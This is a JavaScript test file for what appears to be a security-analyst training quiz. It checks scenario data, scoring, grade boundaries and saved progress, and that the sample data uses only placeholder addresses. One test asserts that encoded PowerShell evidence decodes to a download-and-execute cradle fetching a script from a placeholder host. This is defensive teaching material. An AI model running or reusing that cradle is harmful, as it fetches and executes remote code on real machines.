import assert from "node:assert/strict";
import { test } from "node:test";

import {
  ATTACK_ID, DIFFICULTY, PROGRESS_KEY, SCENARIOS, TRAINING_CATEGORIES, VERDICTS,
  allStrings, extractIPv4s, filterScenarios, gradeFor, isSafeSampleIp, nextScenario, parseProgress, questionMax,
  recordResult, scenarioById, scenarioFromHash, scenarioTechniques, scoreAnswers, scoreQuestion, validateScenario,
} from "../assets/js/lib/training.js";
import { TOOLS } from "../assets/js/tools.js";
import { TECHNIQUES } from "../assets/js/lib/attack.js";
import { decodePowerShell } from "../assets/js/lib/powershell.js";

const SLUGS = new Set(TOOLS.map((t) => t.slug));

test("training: sixteen scenarios with unique ids, covering every category and verdict", () => {
  assert.equal(SCENARIOS.length, 16);
  const ids = SCENARIOS.map((s) => s.id);
  assert.equal(new Set(ids).size, ids.length, "duplicate scenario id");
  for (const c of TRAINING_CATEGORIES) assert.ok(SCENARIOS.some((s) => s.category === c.id), `no ${c.id} scenario`);
  for (const v of Object.keys(VERDICTS)) assert.ok(SCENARIOS.some((s) => s.verdict === v), `no ${v} scenario`);
  for (const d of Object.keys(DIFFICULTY)) assert.ok(SCENARIOS.some((s) => s.difficulty === Number(d)), `no difficulty ${d}`);
});

test("training: every scenario is well-formed (options, answers, explanations, tool slugs)", () => {
  for (const s of SCENARIOS) assert.deepEqual(validateScenario(s, SLUGS), [], s.id);
  for (const s of SCENARIOS) {
    for (const q of s.questions) {
      assert.ok(q.options.length >= 2, `${s.id}/${q.id} options`);
      for (const a of q.answer) assert.ok(q.options.some((o) => o.id === a), `${s.id}/${q.id} answer ${a}`);
      assert.ok(q.explanation.trim().length > 20, `${s.id}/${q.id} explanation`);
    }
  }
});

test("training: validateScenario catches broken data", () => {
  const good = SCENARIOS[0];
  const broken = structuredClone(good);
  broken.questions[1].answer = ["z"];
  broken.questions[2].explanation = "";
  broken.tools = ["no-such-tool"];
  broken.attack = ["T12"];
  broken.verdict = "fp";
  const problems = validateScenario(broken, SLUGS).join("\n");
  assert.match(problems, /answer z not among options/);
  assert.match(problems, /no explanation/);
  assert.match(problems, /no-such-tool not in TOOLS/);
  assert.match(problems, /bad ATT&CK id T12/);
  assert.match(problems, /does not match verdict/);
  const oneOption = structuredClone(good);
  oneOption.questions[1].options = oneOption.questions[1].options.slice(0, 1);
  assert.match(validateScenario(oneOption, SLUGS).join("\n"), /at least 2 options/);
});

test("training: every ATT&CK id is well-formed and exists in the ATT&CK lookup", () => {
  const known = new Set(TECHNIQUES.map((t) => t.id));
  for (const s of SCENARIOS) {
    for (const id of scenarioTechniques(s)) {
      assert.match(id, ATTACK_ID, `${s.id}: ${id}`);
      assert.ok(known.has(id), `${s.id}: ${id} is not in lib/attack.js, so its link would not resolve`);
    }
  }
});

test("training: sample data only uses documentation, private or loopback IPv4 addresses", () => {
  assert.deepEqual(extractIPv4s("a 203.0.113.5 b 10.0.0.1:443 c 1.2.3.4.5 d Chrome/131.0.0 e 999.1.1.1"), ["203.0.113.5", "10.0.0.1"]);
  assert.equal(isSafeSampleIp("8.8.8.8"), false);
  assert.equal(isSafeSampleIp("172.32.0.1"), false);
  assert.equal(isSafeSampleIp("172.20.0.1"), true);
  let seen = 0;
  for (const s of SCENARIOS) {
    for (const str of allStrings(s)) {
      for (const ip of extractIPv4s(str)) {
        seen++;
        assert.ok(isSafeSampleIp(ip), `${s.id}: ${ip} is not a documentation/private address`);
      }
    }
  }
  assert.ok(seen > 40, "expected plenty of sample IPs to have been checked");
});

test("training: sample domains, URLs and email addresses all end in .example", () => {
  const COMMON_TLDS = /\.(com|net|org|io|ru|cn|info|xyz|top|co|uk|biz|us|de|fr|nl|br|app|dev|online|site|club|cc|tk|su|ua|kr|jp|gov|edu|mil)$/i;
  for (const s of SCENARIOS) {
    for (const str of allStrings(s)) {
      for (const m of str.matchAll(/[a-z][a-z+.-]*:\/\/([^/\s:?"'<>)\]]+)/gi)) assert.ok(m[1].toLowerCase().endsWith(".example"), `${s.id}: URL host ${m[1]}`);
      for (const m of str.matchAll(/[\w.+-]+@([\w-]+(?:\.[\w-]+)+)/g)) assert.ok(m[1].toLowerCase().endsWith(".example"), `${s.id}: email domain ${m[1]}`);
      for (const m of str.matchAll(/\b[a-z0-9-]+(?:\.[a-z0-9-]+)+\b/gi)) {
        if (COMMON_TLDS.test(m[0])) assert.fail(`${s.id}: real-looking domain ${m[0]}`);
      }
    }
  }
});

test("training: the verdict question matches the scenario verdict, and verdicts are mixed", () => {
  for (const s of SCENARIOS) {
    const v = s.questions.find((q) => q.id === "verdict");
    assert.ok(v, s.id);
    assert.deepEqual(v.answer, [s.verdict], s.id);
    assert.deepEqual(v.options.map((o) => o.id).sort(), ["btp", "fp", "tp"], s.id);
  }
  assert.equal(scenarioById("id-impossible-travel-vpn").verdict, "fp");
  assert.equal(scenarioById("ep-psexec-patching").verdict, "btp");
});

test("training: scoring a perfect, empty and wrong attempt", () => {
  const s = scenarioById("phish-credential-harvest");
  const perfect = Object.fromEntries(s.questions.map((q) => [q.id, q.type === "multi" ? q.answer : q.answer[0]]));
  const r = scoreAnswers(s, perfect);
  assert.equal(r.points, r.max);
  assert.equal(r.pct, 100);
  assert.equal(r.grade.letter, "A");
  assert.ok(r.perQuestion.every((q) => q.correct));
  assert.equal(r.max, s.questions.reduce((n, q) => n + questionMax(q), 0));

  const none = scoreAnswers(s, {});
  assert.equal(none.points, 0);
  assert.ok(none.perQuestion.every((q) => !q.correct && !q.answered));

  const wrong = scoreAnswers(s, { verdict: "fp" });
  assert.equal(wrong.perQuestion[0].earned, 0);
  assert.equal(wrong.perQuestion[0].correct, false);
});

test("training: multi-select partial credit is correct picks minus wrong picks, never below zero", () => {
  const q = { id: "m", type: "multi", options: [{ id: "a" }, { id: "b" }, { id: "c" }, { id: "d" }, { id: "e" }], answer: ["a", "b", "c"] };
  assert.equal(questionMax(q), 3);
  assert.deepEqual([scoreQuestion(q, ["a", "b", "c"]).earned, scoreQuestion(q, ["a", "b", "c"]).correct], [3, true]);
  assert.deepEqual([scoreQuestion(q, ["a", "b"]).earned, scoreQuestion(q, ["a", "b"]).correct], [2, false]);
  assert.equal(scoreQuestion(q, ["a", "b", "c", "d"]).earned, 2, "3 right - 1 wrong");
  assert.equal(scoreQuestion(q, ["a", "b", "c", "d"]).correct, false);
  assert.equal(scoreQuestion(q, ["a", "d", "e"]).earned, 0, "1 right - 2 wrong floors at 0");
  assert.equal(scoreQuestion(q, ["d", "e"]).earned, 0);
  assert.equal(scoreQuestion(q, ["a", "a", "a"]).earned, 1, "duplicate picks count once");
  assert.equal(scoreQuestion(q, "a").earned, 1, "a single string is accepted");
  const scaled = { ...q, points: 6 };
  assert.equal(scoreQuestion(scaled, ["a", "b"]).earned, 4);
  const single = { id: "s", type: "single", options: [{ id: "a" }, { id: "b" }], answer: ["b"] };
  assert.equal(scoreQuestion(single, "b").earned, 2);
  assert.equal(scoreQuestion(single, ["a", "b"]).earned, 0, "two picks on a single-choice question is not correct");
});

test("training: grade boundaries", () => {
  assert.equal(gradeFor(100).letter, "A");
  assert.equal(gradeFor(90).letter, "A");
  assert.equal(gradeFor(89).letter, "B");
  assert.equal(gradeFor(75).letter, "B");
  assert.equal(gradeFor(60).letter, "C");
  assert.equal(gradeFor(59).letter, "D");
});

test("training: progress parsing and best-score recording", () => {
  assert.equal(PROGRESS_KEY, "sockit-training");
  assert.deepEqual(parseProgress("not json"), { done: {} });
  assert.deepEqual(parseProgress(null), { done: {} });
  const parsed = parseProgress(JSON.stringify({ done: { "net-beaconing": { best: 50, max: 12, at: "x" }, "made-up": { best: 1, max: 2 }, "net-dns-tunnel": { best: "a", max: 3 } } }));
  assert.deepEqual(parsed, { done: { "net-beaconing": { best: 12, max: 12, at: "x" } } }, "clamps best to max, drops unknown ids and bad values");
  let p = recordResult({ done: {} }, "net-beaconing", 6, 12, "t1");
  p = recordResult(p, "net-beaconing", 4, 12, "t2");
  assert.deepEqual(p.done["net-beaconing"], { best: 6, max: 12, at: "t1" }, "lower score does not replace best");
  p = recordResult(p, "net-beaconing", 11, 12, "t3");
  assert.deepEqual(p.done["net-beaconing"], { best: 11, max: 12, at: "t3" });
});

test("training: lookup helpers, filters and next scenario", () => {
  assert.equal(scenarioFromHash("#ep-lsass-comsvcs")?.id, "ep-lsass-comsvcs");
  assert.equal(scenarioFromHash("#EP-LSASS-COMSVCS")?.id, "ep-lsass-comsvcs");
  assert.equal(scenarioFromHash("#nope"), null);
  assert.equal(scenarioFromHash("#%E0%A4%A"), null, "bad escapes do not throw");
  assert.equal(scenarioFromHash(""), null);
  assert.ok(filterScenarios({ category: "cloud" }).every((s) => s.category === "cloud"));
  assert.ok(filterScenarios({ difficulty: 3 }).every((s) => s.difficulty === 3));
  assert.equal(filterScenarios().length, SCENARIOS.length);
  const first = SCENARIOS[0].id;
  assert.equal(nextScenario(first).id, SCENARIOS[1].id);
  assert.equal(nextScenario(first, [SCENARIOS[1].id]).id, SCENARIOS[2].id, "skips completed ones");
  assert.equal(nextScenario(SCENARIOS.at(-1).id).id, first, "wraps around");
});

test("training: the encoded PowerShell evidence decodes to the download cradle the explanation describes", async () => {
  const s = scenarioById("ep-office-macro");
  const ev = s.evidence.find((e) => e.tool === "powershell-decoder");
  const enc = ev.content.match(/-enc (\S+)/)[1];
  const bytes = Buffer.from(enc, "base64");
  assert.equal(bytes.toString("utf16le"), "IEX (New-Object Net.WebClient).DownloadString('http://cdn-docsync.example/a.ps1')");
  const r = await decodePowerShell(ev.content);
  assert.ok(JSON.stringify(r).includes("cdn-docsync.example"), "the PowerShell decoder tool can decode it");
});

test("training: the base64 smuggling blob really starts with the ZIP header, and the u= value is the username", () => {
  assert.deepEqual([...Buffer.from("UEsDBBQA", "base64")].slice(0, 4), [0x50, 0x4b, 0x03, 0x04]);
  assert.equal(Buffer.from("bWF5YS5vY29ubmVsbA==", "base64").toString(), "maya.oconnell");
});

test("training: answers are not always shown first", async () => {
  const { SCENARIOS, displayOptions } = await import("../assets/js/lib/training.js");
  let shown = 0, first = 0;
  for (const s of SCENARIOS) for (const q of s.questions) {
    if (q.id === "verdict") continue;
    const opts = displayOptions(q);
    assert.equal(opts.length, q.options.length);
    assert.deepEqual(new Set(opts.map((o) => o.id)), new Set(q.options.map((o) => o.id)));
    assert.deepEqual(displayOptions(q).map((o) => o.id), opts.map((o) => o.id), "stable order");
    const right = [].concat(q.answer ?? q.answers ?? q.correct);
    shown++;
    if (right.includes(opts[0].id)) first++;
  }
  assert.ok(first / shown < 0.5, `${first}/${shown} questions still show a right answer first`);
});
